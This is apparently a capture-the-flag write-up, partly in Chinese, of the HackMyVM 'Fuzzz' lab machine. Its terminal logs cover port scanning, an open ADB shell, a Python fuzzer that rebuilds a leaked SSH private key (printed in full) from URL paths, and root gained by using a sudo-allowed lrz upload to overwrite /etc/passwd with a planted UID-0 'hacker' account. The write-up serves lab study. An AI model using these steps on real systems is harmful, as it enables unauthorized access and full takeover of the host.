---
date: 2025-09-08T22:52:58+08:00
title : 'HackMyVM-Fuzzz'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -p 22,5555 192.168.31.87 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-08 10:58 EDT
Nmap scan report for fuzzz (192.168.31.87)
Host is up (0.00051s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey:
|   256 b6:7b:e7:e5:b3:33:c7:ff:db:63:5d:b3:75:0d:e2:dd (ECDSA)
|_  256 0a:ce:e5:c3:de:50:9c:6d:b7:0d:de:73:b8:6c:28:55 (ED25519)
5555/tcp open  adb     Android Debug Bridge (token auth required)
MAC Address: 00:0C:29:98:BE:5F (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Android; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.84 seconds

$ adb connect 192.168.31.87:5555
connected to 192.168.31.87:5555

$ adb shell
/ $ id
uid=1000(runner) gid=1000(runner) groups=1000(runner)

~ $ netstat -tulnp
netstat: showing only processes with your user ID
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:5555            0.0.0.0:*               LISTEN      4305/python3
tcp        0      0 127.0.0.1:80            0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 :::22                   :::*                    LISTEN      -
```

连接有点不稳定 新建一个 ssh-keygen 的 id_rsa

然后 ssh 连接上去进行操作

```text
fuzzz:~$ ./socat TCP-LISTEN:8888,fork TCP4:127.0.0.1:80 &
fuzzz:~$ netstat -tulnp
netstat: showing only processes with your user ID
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:8888            0.0.0.0:*               LISTEN      4434/socat
tcp        0      0 0.0.0.0:5555            0.0.0.0:*               LISTEN      4305/python3
tcp        0      0 127.0.0.1:80            0.0.0.0:*               LISTEN      -
tcp        0      0 :::22                   :::*                    LISTEN      -

$ gobuster dir -u http://192.168.31.87:8888/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,zip
/line                 (Status: 200) [Size: 0]
/line2                (Status: 200) [Size: 0]
/line1                (Status: 200) [Size: 0]
/line3                (Status: 200) [Size: 0]
/line4                (Status: 200) [Size: 0]
/line01               (Status: 200) [Size: 0]
```

都没有内容，我也不知道干啥的

在继续扫一下

```text
$ gobuster dir -u http://192.168.31.87:8888/line -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
/b                    (Status: 200) [Size: 0]
/b3                   (Status: 200) [Size: 0]
```

这啥啊，可能是一串代码啥的，我尝试进行全部  fuzz 出来

```text
exp2.py
import requests
import string

base_url = "http://192.168.31.87:8888/line1/"
chars = string.ascii_uppercase + string.ascii_lowercase + string.digits + '+=/'

prefix = ""
while True:
    found = False
    for c in chars:
        url = base_url + prefix + c
        try:
            response = requests.get(url)
            if response.status_code == 200:
                prefix += c
                print(f"Found character: {c}, current prefix: {prefix}")
                found = True
                break
        except requests.exceptions.RequestException as e:
            print(f"Error requesting {url}: {e}")
            # 可以选择继续或处理异常，这里继续尝试下一个字符
            continue
    if not found:
        print(f"No more characters found. Final string: {prefix}")
        break


$ python exp2.py
Found character: b, current prefix: b
...
Found character: W, current prefix: b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
No more characters found. Final string: b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
```

b3B 是一般未加密的 id_rsa 的前缀

修改源码中的url继续 fuzz

```text
$ cat id_rsa2
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACArnEFFrjDI6rYt5GmUDxMvSeX3pcn0GGBfgo1EQtXpgwAAAJDS3+5f0t/u
XwAAAAtzc2gtZWQyNTUxOQAAACArnEFFrjDI6rYt5GmUDxMvSeX3pcn0GGBfgo1EQtXpgw
AAAEBCjeRitoZJIm1c4i0VD2Muw5nqgb7zC13vMaxS/la+vSucQUWuMMjqti3kaZQPEy9J
5felyfQYYF+CjURC1emDAAAACWFzYWhpQHBoaQECAwQ=
-----END OPENSSH PRIVATE KEY-----


$ ssh-keygen -y -f id_rsa2
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICucQUWuMMjqti3kaZQPEy9J5felyfQYYF+CjURC1emD asahi@phi

$ ssh asahi@192.168.31.87 -i id_rsa2

fuzzz:~$ id
uid=1001(asahi) gid=1001(asahi) groups=1001(asahi)
fuzzz:~$ ls -la
total 16
drwx------    3 asahi    asahi         4096 May 19 13:16 .
drwxr-xr-x    4 root     root          4096 May 19 10:02 ..
lrwxrwxrwx    1 root     root             9 May 19 13:16 .ash_history -> /dev/null
drwxr-sr-x    2 asahi    asahi         4096 May 19 12:50 .ssh
-r--------    1 asahi    asahi           47 May 19 10:51 user.flag
fuzzz:~$ cat user.flag
flag{da39a3ee5e6b4b0d3255bfef95601890afd80709}

fuzzz:~$ sudo -l
Matching Defaults entries for asahi on fuzzz:
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for asahi:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User asahi may run the following commands on fuzzz:
    (ALL) NOPASSWD: /usr/local/bin/lrz
```

接下来用一个支持x11的shell 可以上传文件

就可以上传文件了

```text
$ ssh asahi@192.168.31.87 -i id_rsa2 -X

fuzzz:~$ cd /etc/
fuzzz:/etc$ cat passwd
root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
klogd:x:100:101:klogd:/dev/null:/sbin/nologin
runner:x:1000:1000::/home/runner:/bin/sh
asahi:x:1001:1001::/home/asahi:/bin/sh
uwsgi:x:101:102:uwsgi:/dev/null:/sbin/nologin
```

支持覆盖一下

```text
fuzzz:/etc$ sudo /usr/local/bin/lrz -y
 ZMODEM  Session started
------------------------
 Sent  passwd               00000023be50
fuzzz:/etc$ cat passwd
root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
klogd:x:100:101:klogd:/dev/null:/sbin/nologin
runner:x:1000:1000::/home/runner:/bin/sh
asahi:x:1001:1001::/home/asahi:/bin/sh
uwsgi:x:101:102:uwsgi:/dev/null:/sbin/nologin
hacker:$1$DhMw2ANK$s0Iu1RQPCyn8jbR7asAjl0:0:0::/root:/bin/sh

fuzzz:/etc$ su hacker
Password:
/etc # id
uid=0(root) gid=0(root) groups=0(root)

~ # cat root.flag
flag{46a0e055d5db8d82eee6e7eb3ee3ccf64be3fca2}
```
